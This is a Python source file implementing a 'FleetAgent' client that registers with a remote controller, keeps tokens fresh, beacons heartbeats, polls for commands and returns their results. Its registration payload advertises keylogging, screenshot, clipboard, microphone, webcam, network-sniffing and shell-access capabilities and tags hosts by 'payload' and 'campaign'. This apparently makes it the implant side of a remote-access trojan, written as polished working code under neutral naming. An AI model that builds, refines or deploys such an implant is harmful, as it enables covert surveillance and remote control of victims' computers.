"""
Fleet agent implementation using REST API.

Production-quality rewrite with:
- Thread-safe HTTP client (session-per-request)
- Full token lifecycle with refresh support
- Proper async architecture with threading.Event shutdown
- Specific exception handling with stack traces
- Security hardening (cert pinning, key validation, log sanitization)
- Audit logging for auth events
- Robust metrics collection
"""

from __future__ import annotations

import asyncio
import base64
import json
import logging
import socket
import threading
import time
from json import JSONDecodeError
from typing import Any, Final
from urllib.parse import urlparse

import requests
from requests.adapters import HTTPAdapter
from requests.exceptions import ConnectionError as RequestsConnectionError
from requests.exceptions import Timeout

from agent_controller import (
    Agent,
    AgentCapabilities,  # noqa: F401 – re-exported for downstream consumers
    AgentMetadata,  # noqa: F401
    Command,  # noqa: F401
    CommandPriority,  # noqa: F401
    CommandStatus,  # noqa: F401
    SecureChannel,  # noqa: F401
)

logger = logging.getLogger(__name__)
audit_logger = logging.getLogger(f"{__name__}.audit")

# ---------------------------------------------------------------------------
# Constants
# ---------------------------------------------------------------------------

_MAX_LOG_BODY_CHARS: Final[int] = 200
"""Maximum characters of an HTTP response body to include in log messages."""

_TOKEN_LOG_PREFIX_LEN: Final[int] = 8
"""Number of characters to show when logging a redacted token."""

# Pre-import system metrics at module level (avoid repeated dynamic import)
_get_sys_metrics: Any = None
try:
    from utils.system_info import get_system_metrics as _sys_metrics

    _get_sys_metrics = _sys_metrics
except ImportError:
    pass


# ---------------------------------------------------------------------------
# Helpers
# ---------------------------------------------------------------------------


def _truncate(text: str, max_len: int = _MAX_LOG_BODY_CHARS) -> str:
    """Truncate *text* for safe logging, appending an ellipsis if trimmed."""
    if len(text) <= max_len:
        return text
    return text[:max_len] + "…[truncated]"


def _redact_token(token: str | None) -> str:
    """Return a safely-loggable representation of a token."""
    if not token:
        return "<none>"
    if len(token) <= _TOKEN_LOG_PREFIX_LEN:
        return "***"
    return token[:_TOKEN_LOG_PREFIX_LEN] + "***"


# ---------------------------------------------------------------------------
# Certificate fingerprint pinning adapter
# ---------------------------------------------------------------------------


class _FingerprintAdapter(HTTPAdapter):
    """HTTPS adapter that verifies the server certificate's SHA-256 fingerprint.

    urllib3 natively supports ``assert_fingerprint``; this adapter wires it
    into the ``requests`` session so every HTTPS request validates the TLS
    peer certificate against the expected digest.  On mismatch urllib3 raises
    an ``ssl.SSLError``.
    """

    def __init__(self, fingerprint: str, **kwargs: Any) -> None:
        self._fingerprint = fingerprint
        super().__init__(**kwargs)

    def init_poolmanager(self, *args: Any, **kwargs: Any) -> None:  # type: ignore[override]
        kwargs["assert_fingerprint"] = self._fingerprint
        super().init_poolmanager(*args, **kwargs)


# ---------------------------------------------------------------------------
# FleetAgent
# ---------------------------------------------------------------------------


class FleetAgent(Agent):
    """Agent implementation that communicates via the Fleet REST API.

    All HTTP I/O is performed inside ``run_in_executor`` to avoid blocking
    the async event loop.  Tokens are guarded by a ``threading.Lock`` and
    the shutdown signal uses a ``threading.Event`` so it can be raised from
    any thread.
    """

    # ----- construction / teardown ----------------------------------------

    def __init__(self, config: dict[str, Any]) -> None:
        super().__init__(config)

        # --- Token state (guarded by _token_lock) -------------------------
        self._token_lock = threading.Lock()
        self._access_token: str | None = None
        self._refresh_token: str | None = None
        self._token_expires_at: float = 0.0  # epoch seconds
        self.controller_public_key: str | None = None

        # --- Controller URL ------------------------------------------------
        url: str = self.controller_url or "http://localhost:8080/api/v1/fleet"
        self.controller_url: str = url.rstrip("/")

        # --- Security: optional certificate fingerprint pinning -----------
        self._verify_cert_fingerprint: str | None = config.get("verify_cert_fingerprint")

        # --- Shutdown event (thread-safe) ----------------------------------
        self._shutdown_event = threading.Event()

        # --- Background task handles (set by start()) ---------------------
        self._heartbeat_task: asyncio.Task | None = None
        self._command_listener_task: asyncio.Task | None = None

    # -- Token accessors (thread-safe) -------------------------------------

    def _get_access_token(self) -> str | None:
        """Return current access token under lock."""
        with self._token_lock:
            return self._access_token

    def _get_refresh_token(self) -> str | None:
        """Return current refresh token under lock."""
        with self._token_lock:
            return self._refresh_token

    def _set_tokens(
        self,
        access: str | None,
        refresh: str | None,
        expires_in: float | None = None,
    ) -> None:
        """Atomically update both tokens and the expiry timestamp."""
        with self._token_lock:
            self._access_token = access
            self._refresh_token = refresh
            if expires_in is not None and expires_in >= 0:
                self._token_expires_at = time.monotonic() + expires_in
            elif access is None:
                self._token_expires_at = 0.0

    def _is_token_expired(self) -> bool:
        """Check whether the access token has expired (or will within 30 s)."""
        with self._token_lock:
            if self._access_token is None:
                return True
            if self._token_expires_at <= 0:
                return True  # no expiry information – treat as expired to force refresh
            return time.monotonic() >= (self._token_expires_at - 30)

    def _clear_tokens(self) -> None:
        """Clear all tokens (e.g. on 401)."""
        self._set_tokens(None, None, None)

    # ----- Lifecycle ------------------------------------------------------

    async def start(self) -> None:
        """Start the agent: register, then launch background loops."""
        self.running = True
        self.start_time = time.time()

        success = await self._register()
        if not success:
            logger.error("Initial registration failed – retrying in background.")

        self._heartbeat_task = asyncio.create_task(self._heartbeat_loop(), name="fleet-heartbeat")
        self._command_listener_task = asyncio.create_task(
            self._command_listener(), name="fleet-cmd-listener"
        )

        logger.info("FleetAgent %s started", self.agent_id)

    def request_shutdown(self) -> None:
        """Thread-safe shutdown signal (can be called from any thread)."""
        self._shutdown_event.set()
        self.running = False

    async def stop(self) -> None:
        """Stop the agent and release all resources."""
        self._shutdown_event.set()
        self.running = False

        for task in (self._heartbeat_task, self._command_listener_task):
            if task is not None:
                task.cancel()
                try:
                    await task
                except asyncio.CancelledError:
                    pass
                except Exception:  # pylint: disable=broad-except
                    logger.warning(
                        "Unexpected error while cancelling task %s",
                        getattr(task, "get_name", lambda: "?")(),
                        exc_info=True,
                    )

        logger.info("FleetAgent %s stopped", self.agent_id)

    # ----- HTTP transport -------------------------------------------------

    def _make_session(self) -> requests.Session:
        """Create a fresh, short-lived ``requests.Session``.

        If ``verify_cert_fingerprint`` is configured, an SSL adapter with
        fingerprint verification would be attached here.  The session is
        always closed by the caller in a ``finally`` block.
        """
        session = requests.Session()
        if self._verify_cert_fingerprint:
            # Attach a transport adapter that pins the server cert by
            # SHA-256 fingerprint.  urllib3 will raise ssl.SSLError on
            # mismatch during the TLS handshake.
            adapter = _FingerprintAdapter(self._verify_cert_fingerprint)
            session.mount("https://", adapter)
            session.verify = True
        return session

    async def _request(
        self, method: str, endpoint: str, *, skip_auth: bool = False, **kwargs: Any
    ) -> requests.Response | None:
        """Perform an HTTP request on the executor (non-blocking).

        A new ``requests.Session`` is created and closed per call to avoid
        cross-thread sharing.  The ``Authorization`` header is attached from
        the current token under lock unless *skip_auth* is ``True``.
        """
        url = f"{self.controller_url}{endpoint}"

        headers: dict[str, str] = kwargs.pop("headers", {})
        if not skip_auth:
            token = self._get_access_token()
            if token is not None:
                headers["Authorization"] = f"Bearer {token}"
            else:
                logger.debug("No access token for request to %s", endpoint)

        if "timeout" not in kwargs:
            kwargs["timeout"] = 10

        # Request signing (deterministic JSON for signature verification)
        sign_requests: bool = self.config.get("sign_requests", False)
        json_body = kwargs.get("json")
        if sign_requests and json_body and self.private_key:
            body_bytes = json.dumps(json_body, separators=(",", ":"), ensure_ascii=False).encode(
                "utf-8"
            )
            signature = self.secure_channel.sign(body_bytes)
            headers["X-Signature"] = base64.b64encode(signature).decode("ascii")
            kwargs.pop("json", None)
            kwargs["data"] = body_bytes
            headers["Content-Type"] = "application/json"

        loop = asyncio.get_running_loop()

        def _do_request() -> requests.Response | None:
            session = self._make_session()
            try:
                return session.request(method, url, headers=headers, **kwargs)
            except RequestsConnectionError:
                logger.error("Connection error: %s %s", method, url, exc_info=True)
                return None
            except Timeout:
                logger.error("Request timed out: %s %s", method, url, exc_info=True)
                return None
            except OSError:
                logger.error("OS-level network error: %s %s", method, url, exc_info=True)
                return None
            finally:
                try:
                    session.close()
                except Exception:
                    logger.debug("Failed to close request session", exc_info=True)

        return await loop.run_in_executor(None, _do_request)

    # ----- Registration & token refresh -----------------------------------

    def _resolve_local_ip(self) -> str:
        """Return the local IP used to reach the controller."""
        try:
            from utils.system_info import get_system_info

            ip = str(get_system_info().get("local_ip", "")).strip()
            if ip and ip != "127.0.0.1":
                return ip
        except Exception:
            pass
        try:
            parsed = urlparse(self.controller_url)
            host = parsed.hostname
            if host:
                port = parsed.port or (443 if parsed.scheme == "https" else 80)
                with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as sock:
                    sock.connect((host, port))
                    return str(sock.getsockname()[0])
        except OSError:
            pass
        try:
            return str(socket.gethostbyname(socket.gethostname()))
        except OSError:
            return "unknown"

    async def _register(self) -> bool:
        """Register with the fleet controller via REST API."""
        try:
            loop = asyncio.get_running_loop()
            ip_address: str = await loop.run_in_executor(None, self._resolve_local_ip)

            payload_tags: list[str] = []
            payload_id = str(self.config.get("payload_id", "") or "")
            if payload_id:
                payload_tags.append(f"payload:{payload_id}")
            campaign = str(self.config.get("campaign", "") or "")
            if campaign:
                payload_tags.append(f"campaign:{campaign}")
            extra_tags = self.config.get("tags", [])
            if isinstance(extra_tags, list):
                payload_tags.extend(str(t) for t in extra_tags if t)

            payload: dict[str, Any] = {
                "agent_id": self.agent_id,
                "hostname": self.hostname,
                "platform": self.platform,
                "version": self.version,
                "public_key": (self.public_key.decode("utf-8") if self.public_key else ""),
                "capabilities": {
                    "keylogging": self.capabilities.keylogging,
                    "screenshots": self.capabilities.screenshots,
                    "file_upload": self.capabilities.file_upload,
                    "file_download": self.capabilities.file_download,
                    "clipboard_monitor": self.capabilities.clipboard_monitor,
                    "microphone_record": self.capabilities.microphone_record,
                    "webcam_capture": self.capabilities.webcam_capture,
                    "process_monitor": self.capabilities.process_monitor,
                    "network_sniff": self.capabilities.network_sniff,
                    "shell_access": self.capabilities.shell_access,
                },
                "metadata": {
                    "mac_address": self.mac_address,
                    "ip_address": ip_address,
                },
                "tags": payload_tags,
                "payload_id": payload_id or None,
            }
            enrollment_key = str(self.config.get("enrollment_key", "") or "")
            if enrollment_key:
                payload["enrollment_key"] = enrollment_key

            resp = await self._request("POST", "/register", json=payload)

            if resp is not None and resp.status_code == 200:
                try:
                    data: dict[str, Any] = resp.json()
                except JSONDecodeError:
                    logger.error(
                        "Registration response is not valid JSON: %s",
                        _truncate(resp.text),
                    )
                    return False

                access = data.get("access_token")
                refresh = data.get("refresh_token")
                expires_in = data.get("expires_in")  # seconds

                if not access:
                    logger.error("Registration response missing access_token")
                    audit_logger.error(
                        "REGISTER FAIL agent=%s reason=missing_access_token",
                        self.agent_id,
                    )
                    return False

                if not refresh:
                    logger.warning(
                        "Registration response missing refresh_token – "
                        "token refresh will not be available"
                    )

                self._set_tokens(access, refresh, expires_in)

                # --- controller public key (REQUIRED for secure channel) ---
                controller_key = data.get("controller_public_key")
                if not controller_key:
                    logger.error(
                        "Registration response missing controller_public_key – "
                        "aborting (potential MITM)"
                    )
                    audit_logger.error(
                        "REGISTER FAIL agent=%s reason=missing_controller_public_key",
                        self.agent_id,
                    )
                    self._clear_tokens()
                    return False

                self.controller_public_key = controller_key
                self.secure_channel.set_remote_key(controller_key.encode())
                logger.info("Secure channel established with controller")

                self.registered = True
                audit_logger.info(
                    "REGISTER OK agent=%s token=%s",
                    self.agent_id,
                    _redact_token(access),
                )
                logger.info("Agent %s registered successfully", self.agent_id)
                return True

            # Non-200 response
            status = resp.status_code if resp else "no_response"
            body = _truncate(resp.text) if resp else ""
            logger.error("Registration failed: status=%s body=%s", status, body)
            audit_logger.error("REGISTER FAIL agent=%s status=%s", self.agent_id, status)
            return False

        except RequestsConnectionError:
            logger.error("Registration connection error", exc_info=True)
            audit_logger.error("REGISTER FAIL agent=%s reason=connection_error", self.agent_id)
            return False
        except Timeout:
            logger.error("Registration timed out", exc_info=True)
            audit_logger.error("REGISTER FAIL agent=%s reason=timeout", self.agent_id)
            return False
        except Exception:  # pylint: disable=broad-except
            logger.error("Registration error", exc_info=True)
            audit_logger.error("REGISTER FAIL agent=%s reason=unexpected", self.agent_id)
            return False

    async def _refresh_access_token(self) -> bool:
        """Attempt to refresh the access token using the refresh token.

        Returns ``True`` if a new access token was obtained, ``False`` if
        the caller should fall back to full re-registration.
        """
        refresh = self._get_refresh_token()
        if not refresh:
            logger.debug("No refresh token available – cannot refresh")
            return False

        try:
            payload = {
                "agent_id": self.agent_id,
                "refresh_token": refresh,
            }
            resp = await self._request("POST", "/token/refresh", skip_auth=True, json=payload)

            if resp is not None and resp.status_code == 200:
                try:
                    data = resp.json()
                except JSONDecodeError:
                    logger.warning(
                        "Token refresh response is not valid JSON: %s",
                        _truncate(resp.text),
                    )
                    return False

                new_access = data.get("access_token")
                new_refresh = data.get("refresh_token", refresh)
                expires_in = data.get("expires_in")

                if not new_access:
                    logger.warning("Token refresh response missing access_token")
                    return False

                self._set_tokens(new_access, new_refresh, expires_in)
                audit_logger.info(
                    "TOKEN_REFRESH OK agent=%s token=%s",
                    self.agent_id,
                    _redact_token(new_access),
                )
                logger.info("Access token refreshed successfully")
                return True

            status = resp.status_code if resp else "no_response"
            logger.warning("Token refresh failed: status=%s", status)
            audit_logger.warning("TOKEN_REFRESH FAIL agent=%s status=%s", self.agent_id, status)
            return False

        except (RequestsConnectionError, Timeout):
            logger.warning("Token refresh network error", exc_info=True)
            return False
        except Exception:  # pylint: disable=broad-except
            logger.warning("Token refresh unexpected error", exc_info=True)
            return False

    async def _ensure_authenticated(self) -> bool:
        """Ensure we have a valid access token.

        Tries, in order:
        1. Current token is still valid → return True
        2. Refresh the token → return True
        3. Full re-registration → return result
        """
        if not self._is_token_expired():
            return True

        logger.info("Access token expired or missing – attempting refresh")
        if await self._refresh_access_token():
            return True

        logger.info("Refresh failed – falling back to re-registration")
        self.registered = False
        return await self._register()

    # ----- Background loops -----------------------------------------------

    async def _heartbeat_loop(self) -> None:
        """Send periodic heartbeats via REST."""
        try:
            while not self._shutdown_event.is_set():
                try:
                    await self._heartbeat_tick()
                    await asyncio.sleep(self.heartbeat_interval)
                except (RequestsConnectionError, Timeout):
                    logger.error("Heartbeat network error", exc_info=True)
                    await asyncio.sleep(5)
                except Exception:  # pylint: disable=broad-except
                    logger.error("Heartbeat loop error", exc_info=True)
                    await asyncio.sleep(5)
        except asyncio.CancelledError:
            logger.debug("Heartbeat loop cancelled – cleaning up")

    async def _heartbeat_tick(self) -> None:
        """Execute a single heartbeat cycle (extracted for clean cancellation)."""
        if not self.registered and not await self._register():
            await asyncio.sleep(self.reconnect_interval)
            return

        # Proactively refresh token if close to expiry
        if self._is_token_expired():
            await self._ensure_authenticated()
            if not self.registered:
                await asyncio.sleep(self.reconnect_interval)
                return

        self.uptime = time.time() - self.start_time

        metrics = await asyncio.get_running_loop().run_in_executor(None, self._get_system_metrics)

        if metrics is not None:
            metrics_payload: dict[str, Any] = {
                "cpu": metrics.get("cpu_percent"),
                "memory": metrics.get("memory_percent"),
                "memory_mb": metrics.get("memory_mb"),
                "disk_percent": metrics.get("disk_percent"),
                "disk_free_gb": metrics.get("disk_free_gb"),
            }
        else:
            metrics_payload = {}

        payload: dict[str, Any] = {
            "status": "ONLINE",
            "uptime": self.uptime,
            "metrics": metrics_payload,
        }

        resp = await self._request("POST", "/heartbeat", json=payload)

        if resp is not None and resp.status_code == 401:
            logger.warning("Heartbeat returned 401 – re-authenticating")
            audit_logger.warning("HEARTBEAT 401 agent=%s", self.agent_id)
            self.registered = False
            self._clear_tokens()
        elif resp is None or resp.status_code != 200:
            status = resp.status_code if resp else "no_response"
            logger.warning("Heartbeat failed: status=%s", status)
            audit_logger.warning(
                "HEARTBEAT FAIL agent=%s status=%s",
                self.agent_id,
                status,
            )

    async def _command_listener(self) -> None:
        """Poll the controller for pending commands."""
        try:
            while not self._shutdown_event.is_set():
                try:
                    await self._command_poll_tick()
                    await asyncio.sleep(5)  # poll interval
                except (RequestsConnectionError, Timeout):
                    logger.error("Command listener network error", exc_info=True)
                    await asyncio.sleep(5)
                except Exception:  # pylint: disable=broad-except
                    logger.error("Command listener error", exc_info=True)
                    await asyncio.sleep(5)
        except asyncio.CancelledError:
            logger.debug("Command listener cancelled – cleaning up")

    async def _command_poll_tick(self) -> None:
        """Execute a single command-poll cycle (extracted for clean cancellation)."""
        if not self.registered:
            await asyncio.sleep(5)
            return

        resp = await self._request("GET", "/commands")

        if resp is not None and resp.status_code == 200:
            try:
                data = resp.json()
            except JSONDecodeError:
                logger.warning(
                    "Invalid JSON in command poll: %s",
                    _truncate(resp.text),
                )
                data = {}

            commands = data.get("commands", [])
            for cmd_data in commands:
                await self._process_command(cmd_data)

        elif resp is not None and resp.status_code == 401:
            logger.warning("Command poll returned 401 – re-authenticating")
            self.registered = False
            self._clear_tokens()

    # ----- Command processing ---------------------------------------------

    async def _process_command(self, cmd_data: dict[str, Any]) -> None:
        """Process a single received command and POST the result back."""
        cmd_id: str | None = cmd_data.get("command_id")
        action: str = cmd_data.get("action", "")
        params: dict[str, Any] = cmd_data.get("parameters", {})

        logger.info("Received command %s: %s", cmd_id, action)

        handler = self.command_handlers.get(action) if action else None
        success = False
        result: dict[str, Any] = {}
        error: str | None = None

        if handler:
            try:
                loop = asyncio.get_running_loop()
                result = await loop.run_in_executor(None, handler, params)
                if isinstance(result, dict) and result.get("error"):
                    success = False
                    error = str(result.get("error"))
                elif isinstance(result, dict):
                    success = True
                else:
                    result = {"result": result}
                    success = True
            except Exception as exc:  # pylint: disable=broad-except
                error = f"Command execution failed: {exc}"
                logger.error(
                    "Command %s (%s) execution failed",
                    cmd_id,
                    action,
                    exc_info=True,
                )
        else:
            error = f"Unknown action: {action}"

        resp_payload: dict[str, Any] = {
            "result": result,
            "success": success,
            "error": error,
        }

        max_retries = 3
        for attempt in range(max_retries):
            resp = await self._request("POST", f"/commands/{cmd_id}/response", json=resp_payload)
            if resp is not None and resp.status_code < 500:
                break
            if attempt < max_retries - 1:
                await asyncio.sleep(2**attempt)
                logger.warning(
                    "Retrying command response for %s (attempt %d/%d)",
                    cmd_id,
                    attempt + 2,
                    max_retries,
                )
            else:
                logger.error(
                    "Failed to deliver command response for %s after %d attempts",
                    cmd_id,
                    max_retries,
                )

    # ----- System metrics -------------------------------------------------

    @staticmethod
    def _get_system_metrics() -> dict[str, Any] | None:
        """Collect system metrics.

        Returns ``None`` on failure instead of fake zeroes so the caller
        can decide how to handle missing data.
        """
        if _get_sys_metrics is not None:
            try:
                metrics = _get_sys_metrics()
                return metrics if isinstance(metrics, dict) else None
            except Exception:  # pylint: disable=broad-except
                logger.warning("System metrics collection failed", exc_info=True)
        return None
